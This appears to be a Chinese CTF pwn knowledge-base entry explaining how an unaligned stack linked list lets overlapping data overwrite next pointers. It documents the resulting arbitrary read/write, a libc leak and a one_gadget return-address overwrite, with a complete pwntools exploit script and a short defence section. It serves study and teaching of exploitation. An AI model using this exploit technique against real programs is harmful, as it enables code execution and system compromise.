---
id: binary-pwn-stack-note-linkedlist-next-pointer-overflow-arb-rw-onegadget
title: 栈上 NOTE 链表 next = node + strlen(data) + 5 且不按结构体对齐：edit 写 data 即可改写下一块的 next 指针，show 当任意读、add 当任意写，泄 __libc_start_main 后把 one_gadget 写到返回地址
type: scenario
domain: binary
path: binary/pwn/stack
technique: stack-note-next-pointer-overwrite-arb-rw-onegadget
tags:
- pwn
- stack
- i386
- linked-list
- next-pointer
- arbitrary-read-write
- libc-leak
- onegadget
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:42:21+08:00'
  notes: 已对照原文与截图核对：栈上 NOTE 链表 next = node + strlen(data) + 5、edit fgets(data,128) 改写后块 next、show 打印 Next note 任意读、add 沿 next 写、note+0x4200-0x20/+0x40/+8 与 0x18637、0x5fbc5 均来自原文 exp；PoC 为等价整理，未复跑。
url: /docs/binary/pwn/stack/binary-pwn-stack-note-linkedlist-next-pointer-overflow-arb-rw-onegadget/
draft: false
kb_aliases:
- 栈上 NOTE 链表 next 指针覆盖
- next = node + strlen + 5 重叠
- edit data 改 next 任意读写
- show Next note 泄漏 libc
- stack linked list next overwrite arbitrary rw
---

## 一句话结论

程序在栈上维护一个 `struct NOTE { NOTE *next; char data[128]; }` 链表，新节点地址是 `node->next = node + strlen(node->data) + 5`（按输入长度紧挨着摆、完全不对齐）。因此「下一块 NOTE」的 `next` 字段就落在前一块 `data[128]` 的覆盖范围内：`edit` 用 `fgets(node->data, 128)` 写 data 时，写到的后几个字节就是后面 NOTE 的 `next`。把某个 `next` 改成任意栈地址后：`show(id)` 会打印 `Next note: 0x%x`（读 next 的值 → 任意 4 字节读），`add` 会顺着 next 在该处放新 note（写 → 任意 4 字节写）。先用它把 next 指到 main 返回地址槽读出 `__libc_start_main+247` 算 libc 基址，再把 next 指到返回地址前 8 字节处 `add(p32(one_gadget)*2)`，程序正常退出时 `ret` 到 one_gadget。

## 原理

- **结构体与存放位置**：`struct NOTE { struct NOTE* next; char data[128]; };`，`vuln()` 里 `NOTE buffer[128]` 就摆在栈上（[ebp-0x420C] 起，后面就是 main 的栈帧/返回地址），由 `add/edit/show/dump/quit` 菜单操作。
- **紧挨着摆放的 next 公式**：`node->next = (node + strlen(node->data) + 5)`——下一个 note 的地址由上一块 data 的字符串长度决定，不按 `sizeof(NOTE)` 对齐。`add("aa")` 后经 `show(0)` 打印 `Next note: 0xffe8b514` → 直接泄出栈地址；内存里 next 后面紧跟 `data`（`aa`）。
- **前一块 data 覆盖后一块的 next**：因为下一块从 `node + strlen + 5` 开始，它的 `next` 字段（4 字节）就落在上一块 `data[128]` 的末尾范围内（data 从 node+4 起算 128 字节）。`edit` 的 `fgets(node->data, 128, stdin)` 能写满 127 字节，足够把后一块的 `next` 改写为任意值——这就是「溢出改 next」（不是越过 data 数组的溢出，而是紧邻布局重叠）。
- **任意读（show）**：`show(id)` 打印 `Next note: 0x%x`（即该 note 的 next 值）。把某 note 的 next 指到目标地址，`show` 该 note（id 要按 `dump` 看到的位置对）就能读出目标地址处的 4 字节。
- **任意写（add）**：`add` 沿着 next 指针放置新 note（`node->next` 与 `node->data[0]` 被用来定位并写入，原文：「add 函数则是通过 `node->next` 和 `node->data[0]` 来添加新的 note 的」）。把 next 指到目标地址后 `add(...)`，新 note 的 `next`/`data` 就覆盖目标地址——写 4 字节。
- **两步利用**：
  1. 泄：把 next 一步步指到 main 保存的返回地址（stack note 指针 + 0x4200 - 0x20 附近，再 +0x40 + 8），`show` 读出 `__libc_start_main+247`；`libc_base = leak − 0x18637`（原 exp 实测偏移），算 `one_gadget`。
  2. 写：把 next 改到「返回地址 − 8」，`add(p32(one_gadget)*2)` 让新 note 的 data（两个 dword）盖到返回地址；菜单选退出 → main 返回跳到 one_gadget。
- **id 注意**：`show` 与 `dump` 输出的是按链表位置算的 id，`edit` 的 `find_node_by_id` 按链表找；note 的位置/数量不同，id 会变（原文提示：看 dump 输出确定要泄漏的 note 在哪个位置）。
- **保护**：Partial RELRO、No canary、NX、No PIE——栈上数据可读可写 + 返回地址可被「逻辑写」改掉；不需要栈溢出也不受 NX 影响（走 one_gadget）。

## 触发条件

- 栈上链表节点大小 `4 + 128` 但下一个节点由 `strlen` 决定偏移（`+5`），导致下一节点的 `next` 字段落在上一节点的 `data` 可写范围内。
- `edit` 能向 `data` 写满 128 字节（`fgets(data, 128)` 最多 127 + NUL），足以覆盖 next 字段的 4 字节。
- `show` 会把 next 指针的值打印出来（`Next note: 0x...`），`add` 会按 next 指针写新节点——构成任意读/写。
- 栈上 note 指针与 main 返回地址的相对偏移已知（本实例 ~0x4200，gdb 可量）；有 libc 可泄（`__libc_start_main+247` 返回地址槽）并能算 one_gadget。
- 程序从菜单退出会回到 main 的 `ret`（不是 `_exit`），one_gadget 才能生效。

## 利用步骤

1. `add("aa")` 建第一个 note，`show(0)` 读 `Next note: 0x...` 得栈上 note 指针 `note`。
2. `edit(0, "a"*4 + p32(note + 0x4200 - 0x20))`：利用 data 写改写后续 note 的 next，令其指向「main 返回地址槽附近」。
3. `add("bb")` 让程序顺着被改的 next 放新 note；按 dump 的 id 找到对应 note。
4. `edit(2, "b"*4 + p32(note + 0x4200 - 0x20 + 0x40 + 8))` 把某 note 的 next 调到真正存 `__libc_start_main+247` 的槽；`show(4)` 打印 `Next note: 0x...` 得 leak。
5. `libc_base = leak − 0x18637`；`one = libc_base + 0x5fbc5`（偏移用题目 libc 核对）。
6. `edit(2, "b"*4 + p32(note + 0x4200 - 0x20 + 0x40))` 把 next 调到「返回地址 − 8」；`add(p32(one)*2)` 用新 note 的 data 盖掉返回地址。
7. 选 `5`（quit/exit）退出循环 → main 返回 → one_gadget。

## PoC

```python
from pwn import *
p = process('./chall')                  # 原题远程地址略
libc = ELF('./libc-2.23.so.i386')
libc_start_ret_off = 0x18637            # __libc_start_main_ret 在 libc 内的偏移（原 exp 实测）

def add(data):
    p.sendlineafter(b"Your action: ", b"1")
    p.sendlineafter(b"Input your note: ", data)
def edit(idx, data):
    p.sendlineafter(b"Your action: ", b"2")
    p.sendlineafter(b"Which note to edit: ", str(idx).encode())
    p.sendlineafter(b"Your new data: ", data)
def show(idx):
    p.sendlineafter(b"Your action: ", b"3")
    p.sendlineafter(b"Which note to show: ", str(idx).encode())

add(b"aa")
show(0)
p.recvuntil(b"Next note: 0x"); note = int(p.recv(8), 16)   # 栈上 note 指针

edit(0, b"a" * 4 + p32(note + 0x4200 - 0x20))
add(b"bb")
edit(2, b"b" * 4 + p32(note + 0x4200 - 0x20 + 0x40 + 8))
show(4)
p.recvuntil(b"Next note: 0x"); libc_main = int(p.recv(8), 16)   # __libc_start_main+247

libc_base = libc_main - libc_start_ret_off
one = libc_base + 0x5fbc5                 # one_gadget，随 libc 版本
edit(2, b"b" * 4 + p32(note + 0x4200 - 0x20 + 0x40))
add(p32(one) * 2)                          # 新 note 的 data 覆盖 main 返回地址
p.sendlineafter(b"Your action: ", b"5")   # quit → main ret → one_gadget
p.interactive()
```

说明：`0x4200`、`-0x20`、`+0x40`、`note+…` 的加减与 id（0/2/4）都是原 exp 在其二进制布局下的实测值；换二进制需先 `dump` 看 id 并 gdb 校准 note 指针与返回地址的差值。原 exp 的 add/edit/show 协议是菜单 `Your action: ` / `Input your note: ` / `Which note to edit: ` / `Which note to show: `。

## 变体与关联

- **堆上同类「链表 next 清空/越界」**：[[binary-pwn-heap-singly-linked-list-remove-bugs-uaf-format-string-got-onegadget]]、[[binary-pwn-heap-circular-dlist-delete-count1-uaf]]。
- **栈上索引/指针任意读写**：[[binary-pwn-stack-index-arbitrary-rw-main-frame-leak-ret2main-rop]]、[[binary-pwn-heap-menu-negative-index-show-leak]]。
- **变体**：如果 `show` 只打 data 不打 next，则只能靠 data 读（把 next 指到目标后 add 一个 note 让 data 落过去再 show）；如果 `add` 不接受带 NUL 的 4 字节，可改用部分覆盖或分两次写。
- **边界**：若 next 校验对齐/范围则改写会失败；若程序退出走 `_exit` 而不是 return，需改为覆盖 GOT 或其他回调。

## 检测与防御

- **代码**：链表节点必须按结构体大小对齐分配（或从独立数组下标），不要让下一节点位置由 `strlen(data)` 决定；对 `next` 读取/使用前做范围校验（是否落在 buffer 区间内）；`edit` 写入大小应为 `data` 字段尺寸并保证 `NUL` 结束。
- **构建**：栈 Canary 与 PIE 可增加难度（但本缺陷不改栈帧本身，主要靠逻辑校验挡）。
- **审计/检测**：搜 `next = ... + strlen(...)`、结构体只含 `next + data` 且栈上数组存放的代码；mem 中 `Next note:` 输出到非栈地址、或 next 值指向 text/libc 范围时可作为利用迹象。
